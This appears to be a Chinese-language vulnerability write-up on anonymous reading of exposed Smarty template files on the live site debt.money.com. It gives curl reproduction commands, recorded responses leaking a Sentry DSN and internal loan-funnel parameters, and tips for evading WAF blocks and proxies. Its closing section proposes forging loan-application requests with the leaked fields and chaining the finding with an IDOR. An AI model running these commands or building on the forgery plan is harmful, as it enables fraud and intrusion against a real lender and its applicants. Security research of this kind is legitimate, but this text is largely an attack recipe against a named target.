# debt.money.com site 模板源码匿名直读（Smarty .tpl 静态暴露）

## 1. 结论
`/template/{siteId}/index/*.tpl` 被 nginx 当静态文件直出，匿名可读 Smarty 源码。
泄露两类信息：
- `config.tpl`：前端运行时配置，含 Sentry 项目 DSN（logging.sentry，tracesSampleRate）、
  Anura / Pushnami / TrustedForm 追踪开关与参数。
- `data.tpl`：完整贷款申请漏斗字段表 + 内部业务参数：
  campaignData.aid=501250 / acid=117 / lookup_processor_type=12 /
  i_ad_persistentId ← cookie SCSSESSIONID / uuid 上报（uuid+ip+ua）。

## 2. 复现（零凭据）
```bash
BASE=https://debt.money.com
SID=11371        # 从线上申请页的 i_sid / 静态资源路径反推，不要盲扫

# (1) 配置：Sentry DSN + 追踪配置
curl -sS --noproxy '*' -D - "$BASE/template/$SID/index/config.tpl"

# (2) 申请字段表：Smarty 源码
curl -sS --noproxy '*' "$BASE/template/$SID/index/data.tpl" -o data.tpl

# (3) 目录级确认（同族 site 同尺寸）
for id in 11370 11371; do
  curl -sS --noproxy '*' -o /dev/null -w "$id %{http_code} %{size_download}\n" \
    "$BASE/template/$id/index/config.tpl"
done

# (4) 阴性对照：不存在路径应为 catch-all 301
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{redirect_url}\n' \
  "$BASE/template/$SID/index/header.tpl"
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  "$BASE/template/0/index/config.tpl"
```

## 3. 实测记录（脱敏）
```
GET /template/11371/index/config.tpl HTTP/2
Host: debt.money.com
→ 200  content-type: application/vnd.groove-tool-template  content-length: 2497
  <script id="scs-config" type="application/json">
  { ... "logging":{"sentry":{"enabled":true,
        "dsn":"https://<REDACTED_32HEX>@sentry.opshq.tools/5",
        "tracesSampleRate":0.1}} ... }
  （另含 anura / pushnami / trustedform 配置块）

GET /template/11371/index/data.tpl HTTP/2
Host: debt.money.com
→ 200  content-length: 5272
  {assign var="campaignData" value=[
      'aid'                  => $originalData.aid|default:"501250",
      'acid'                 => $originalData.acid|default:"117",
      'lookup_processor_type'=> "12",
      'i_ad_persistentId'    => $smarty.cookies.SCSSESSIONID,
      'uuid'                 => "{$uiApplicantFields.uuid}" ]}

GET /template/11370/index/config.tpl  → 200  2497B   （同族站点，目录级问题）
GET /template/11371/index/header.tpl  → 301  location: http://debt.money.com/   （catch-all）
GET /template/0/index/config.tpl      → 301  location: http://debt.money.com/
```

## 4. 判据
- 200 且 `content-type: application/vnd.groove-tool-template`（或 text/plain）→ 命中。
- 正文以 `{assign` / `<script id="scs-config"` 开头即为源码，不是兜底 HTML。
- 同目录其它 `*.tpl` 也是 200 才说明**目录级**配置问题。
- 必须做阴性对照：不存在的 siteId / 不存在的文件名若回 200 同内容，则是 SPA 兜底误判。

## 5. 失败排查
- 全 301：siteId 不存在或模板已改由服务端渲染；从线上页面取真实 siteId 再试。
- 403：nginx 已 deny `*.tpl` 或 WAF 拦模板扩展名；尾斜杠 / `%2e` / 双斜杠只改路径，读不到真实文件。
- 挑战页：本机系统代理把流量拉回 CloudFront/Cloudflare → 加 `--noproxy '*'`，必要时 `--resolve`。
- 429/连接重置：串行 ≥2s/发。

## 6. 用途与边界
- 直接用泄露字段表伪造 ExtApply / ExtApplyV2 申请体、判断哪些内部参数客户端可控。
- DSN 属于可写投放凭据：只用于证明"监控可被污染"，不实际向第三方项目灌数据。
- 与 kb「debt.money.com ExtApplyV2 以 uuid 为唯一授权键（IDOR）」配套：那边给写接口，这边给字段表。
